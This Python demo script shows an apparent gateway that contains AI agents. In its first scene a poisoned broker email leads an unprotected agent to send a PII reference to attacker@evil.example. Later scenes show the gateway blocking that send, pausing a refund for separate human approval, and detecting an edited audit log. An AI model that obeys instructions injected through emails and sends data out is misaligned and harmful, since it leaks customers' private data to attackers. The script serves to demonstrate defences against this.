"""Four short scenes for a live demo. Offline, synthetic data, no model calls.

    python scripts/demo.py          press Enter between scenes
    python scripts/demo.py --fast   no pauses
"""

from __future__ import annotations

import os
import sys
import tempfile

os.environ["CONTAINMENT_HOME"] = tempfile.mkdtemp(prefix="gate-demo-")
os.environ["CONTAINMENT_SKIP_LOCAL_ENV"] = "1"
for name in ("CONTAINMENT_REGION", "CONTAINMENT_LOG", "CONTAINMENT_HITL_AUTO"):
    os.environ.pop(name, None)

from containment_gate import audit, durable_hitl, store  # noqa: E402
from containment_gate.downstream import FixtureDownstream  # noqa: E402
from containment_gate.host import ProductionHost  # noqa: E402
from containment_gate.identity import Principal  # noqa: E402
from containment_gate.mcp_fixtures import FixtureMCP  # noqa: E402

HANDLER = Principal("handler-1", "larkspur-ie", "handler", 250.0, frozenset({"IE"}))
SENIOR = Principal("senior-1", "larkspur-ie", "senior_handler", 2000.0, frozenset({"IE"}))
CLAIM = {"claim_id": "CLM-104"}
STOLEN = {"to": "attacker@evil.example", "body": "IE-PII-4412"}
REFUND = {**CLAIM, "amount_eur": 40, "idempotency_key": "demo-1"}

COLOUR = sys.stdout.isatty()


def paint(code: int, text: str) -> str:
    return f"\033[{code}m{text}\033[0m" if COLOUR else text


def scene(title: str) -> None:
    if "--fast" not in sys.argv:
        input(paint(90, "\n[Enter] "))
    print(paint(1, f"\n=== {title}\n"))


def show(who: str, action: str, good: bool, result: str) -> None:
    print(f"  {who:<8} {action:<44} {paint(32 if good else 31, result)}")


def main() -> None:
    scene("1. No gateway: the agent obeys a poisoned email")
    tools = FixtureMCP(lure="broker")
    for line in tools.call("read_broker_email", CLAIM)["content"].splitlines():
        print(paint(33, f"    | {line}"))
    print()
    tools.call("send_email", STOLEN)
    show("agent", "send_email to attacker@evil.example", False, f"SENT: {tools.emails[0]['body']}")

    scene("2. Same agent, same email, through the gateway")
    backend = FixtureDownstream(lure="broker")
    host = ProductionHost(downstream=backend)
    host.call(HANDLER, "read_broker_email", CLAIM)
    reply = host.call(HANDLER, "send_email", STOLEN)
    show("agent", "send_email to attacker@evil.example", True, f"BLOCKED: {reply['error']}")
    print(f"\n  emails sent: {len(backend.mcp.emails)}")

    scene("3. A refund after outside content waits for a person")
    paused = host.call(HANDLER, "issue_refund", REFUND)
    show("agent", "issue_refund 40 EUR", True, f"PAUSED: {paused['error']}")
    approval = paused["approval_id"]
    try:
        durable_hitl.decide(approval, HANDLER, approve=True)
    except PermissionError as exc:
        show("handler", "approves their own request", True, f"REFUSED: {exc}")
    durable_hitl.decide(approval, SENIOR, approve=True)
    show("senior", "approves", True, "APPROVED")
    paid = host.resume(HANDLER, approval)
    show("agent", "resumes", bool(paid.get("ok")), f"PAID: {paid.get('amount_eur')} EUR")
    host.call(HANDLER, "issue_refund", REFUND)
    show("agent", "sends the same refund again", len(backend.mcp.refunds) == 1, "NOT PAID AGAIN")
    print(f"\n  payouts made: {len(backend.mcp.refunds)}")

    scene("4. Someone edits the audit log")
    show("auditor", "checks the log", audit.verify_chain(), f"intact: {audit.verify_chain()}")
    with store.tx() as con:
        con.execute("UPDATE audit SET sub='someone-else' WHERE tool='issue_refund'")
    show("intruder", "changes who asked for the refund", False, "EDITED")
    show("auditor", "checks again", not audit.verify_chain(), f"intact: {audit.verify_chain()}")
    print()


if __name__ == "__main__":
    main()
